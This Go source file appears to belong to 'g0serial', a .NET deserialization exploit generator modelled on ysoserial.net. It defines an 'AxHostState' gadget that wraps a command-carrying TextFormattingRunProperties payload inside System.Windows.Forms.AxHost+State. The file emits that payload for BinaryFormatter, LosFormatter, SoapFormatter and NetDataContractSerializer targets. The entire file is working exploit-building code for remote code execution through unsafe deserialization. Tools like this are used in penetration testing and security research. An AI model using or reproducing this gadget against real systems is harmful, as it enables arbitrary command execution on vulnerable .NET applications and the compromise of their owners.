package gadget

import (
	"encoding/base64"
	"fmt"

	"g0serial/internal/escape"
	"g0serial/internal/model"
	"g0serial/internal/nrbf"
	"g0serial/internal/spec"
)

func init() { Register(&AxHostState{}) }

const (
	axAsm   = "System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
	axField = "PropertyBagBinary"
)

// payload en byte[]
type AxHostState struct{}

func (*AxHostState) Name() string { return "AxHostState" }

func (*AxHostState) SupportedFormatters() []string {
	return []string{
		spec.FormatterBinaryFormatter, spec.FormatterLosFormatter,
		spec.FormatterSoapFormatter, spec.FormatterNetDataContractSerializer,
	}
}

func (g *AxHostState) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	inner, err := innerBF("TextFormattingRunProperties", cmd, opts)
	if err != nil {
		return nil, err
	}
	b64 := base64.StdEncoding.EncodeToString(inner)

	switch formatter {
	case spec.FormatterBinaryFormatter, spec.FormatterLosFormatter:
		w := nrbf.NewRaw()
		w.Header()
		w.Library(2, axAsm)
		w.ClassWithMembersAndTypes(1, "System.Windows.Forms.AxHost+State",
			[]string{axField}, []byte{7}, [][]byte{{2}}, 2)
		w.ArrayByte(3, inner)
		return w.Bytes(), nil

	case spec.FormatterSoapFormatter:
		body := fmt.Sprintf(`<a1:State id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/System.Windows.Forms.AxHost/System.Windows.Forms%%2C%%20Version%%3D4.0.0.0%%2C%%20Culture%%3Dneutral%%2C%%20PublicKeyToken%%3Db77a5c561934e089">
<PropertyBagBinary id="ref-3" xsi:type="SOAP-ENC:base64">%s</PropertyBagBinary>
</a1:State>`, b64)
		return renderRaw(fmt.Sprintf(soapEnvelope, body), opts, true), nil

	case spec.FormatterNetDataContractSerializer:
		t := `<root>
<w z:Type="System.Windows.Forms.AxHost+State" z:Assembly="` + axAsm + `" xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/" xmlns="">
<PropertyBagBinary z:Type="System.Byte[]" z:Assembly="0">` + escape.XMLText(b64) + `</PropertyBagBinary>
</w>
</root>
`
		return renderRaw(t, opts, true), nil

	default:
		return nil, fmt.Errorf("AxHostState does not support formatter %q", formatter)
	}
}
